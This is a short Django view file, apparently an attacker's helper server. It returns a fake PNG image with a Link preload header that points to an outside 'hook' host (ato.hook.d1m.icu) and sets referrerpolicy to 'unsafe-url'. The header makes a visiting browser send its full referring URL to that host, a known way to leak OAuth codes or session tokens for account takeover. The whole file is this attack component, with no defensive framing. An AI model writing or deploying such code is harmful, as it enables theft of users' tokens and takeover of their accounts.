from django.shortcuts import render
from django.views import View
from django.http import HttpResponse

# Create your views here.
class DynamicIndex(View):
    def get(self, _):
        response = HttpResponse(content_type="image/png")
        response["Link"] = '<https://ato.hook.d1m.icu>; rel="preload"; as="image"; referrerpolicy="unsafe-url"'
        response.content = b'\x89PNG\r\n\x1a\n' + b'\x00' * 100  # dummy image content
        
        return response